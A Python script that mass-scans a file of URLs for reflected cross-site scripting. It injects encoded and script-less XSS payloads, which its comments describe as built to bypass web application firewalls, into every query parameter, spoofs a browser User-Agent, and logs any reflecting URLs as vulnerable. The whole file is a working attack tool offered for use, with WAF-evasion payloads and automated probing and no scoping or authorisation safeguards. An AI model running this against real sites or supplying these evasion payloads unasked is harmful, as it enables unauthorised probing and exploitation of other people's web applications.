import requests
import sys
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

headers = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8"
}

# Double encoding and custom XSS payloads to bypass WAF
payloads = [
    # 1. Double URL Encoded payload (%253C instead of <)
    "%2522%253E%253Cscript%253Ealert%25281%2529%253C%252Fscript%253E", 
    # 2. Hex Encoded Payload
    "\x22\x3e\x3c\x73\x63\x72\x69\x70\x74\x3e\x61\x6c\x65\x72\x74\x28\x31\x29\x3c\x2f\x73\x63\x72\x69\x70\x74\x3e",
    # 3. HTML Entity Encoded
    "&quot;&gt;&lt;script&gt;alert(1)&lt;/script&gt;",
    # 4. WAF Bypass (No script tags)
    '"><svg onload=alert(1)>',
    '"><img src=x onerror=alert(1)>',
    '"><body onload=alert(1)>'
]

def scan_xss(file_path):
    try:
        with open(file_path, 'r') as file:
            urls = file.read().splitlines()
    except FileNotFoundError:
        print(f"[-] File not found: {file_path}")
        return

    print(f"[*] Scanning {len(urls)} URLs for XSS (Double Encoding & WAF Bypass Mode)...")
    print("-" * 90)
    print(f"{'STATUS':<8} | {'PAYLOAD (PREVIEW)':<30} | {'TARGET URL'}")
    print("-" * 90)
    
    for url in urls:
        if "?" not in url:
            continue
            
        parsed_url = urlparse(url)
        params = parse_qs(parsed_url.query)
        
        for param in params:
            for payload in payloads:
                cloned_params = params.copy()
                cloned_params[param] = [payload]
                
                # Rebuilding the query parameters to ensure double encoding is preserved
                new_query = urlencode(cloned_params, doseq=True)
                target_url = urlunparse((
                    parsed_url.scheme, parsed_url.netloc, parsed_url.path,
                    parsed_url.params, new_query, parsed_url.fragment
                ))
                
                try:
                    response = requests.get(target_url, headers=headers, timeout=5, allow_redirects=False)
                    status_code = response.status_code
                    
                    print(f"[{status_code}]".ljust(8) + f" | {payload[:28]:<30} | {target_url}")
                    
                    # Checks if the payload or the executed function is reflected in the source code
                    if payload in response.text or "alert(1)" in response.text:
                        print(f"\n🔥 [VULNERABLE XSS FOUND via Bypass]: {target_url}\n")
                        with open("python_xss_bypass_vuln.txt", "a") as f:
                            f.write(f"[Status: {status_code}] | URL: {target_url}\n")
                            
                except requests.exceptions.RequestException:
                    pass

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Usage: python3 xss_testing1.py <file_name>")
    else:
        scan_xss(sys.argv[1])
